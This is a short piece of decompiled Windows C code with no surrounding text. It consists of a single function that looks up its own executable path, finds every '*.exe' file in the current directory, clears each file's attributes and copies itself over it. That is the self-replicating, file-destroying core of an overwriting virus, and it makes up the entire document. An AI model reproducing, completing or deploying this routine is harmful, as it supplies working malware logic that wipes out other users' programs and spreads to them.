extern char g_5851ea;

int VM_1()
{
    char v0;  // [bp-0x35c]
    char v1;  // [bp-0x330]
    char v2;  // [bp-0x10c]
    unsigned int v4;  // eax
    unsigned int v5;  // eax

    GetModuleFileNameW(NULL, &v2, 0x100);
    v4 = FindFirstFileW(L"*.exe", &v0);
    g_5851ea = v4;
    if (v4 == -1)
        return 1;
    SetFileAttributesW(&v1, 128);
    while (true)
    {
        CopyFileW(&v2, &v1, 0);
        v5 = FindNextFileW(g_5851ea, &v0);
        if (!v5)
            break;
        SetFileAttributesW(&v1, 128);
    }
    return 0;
}
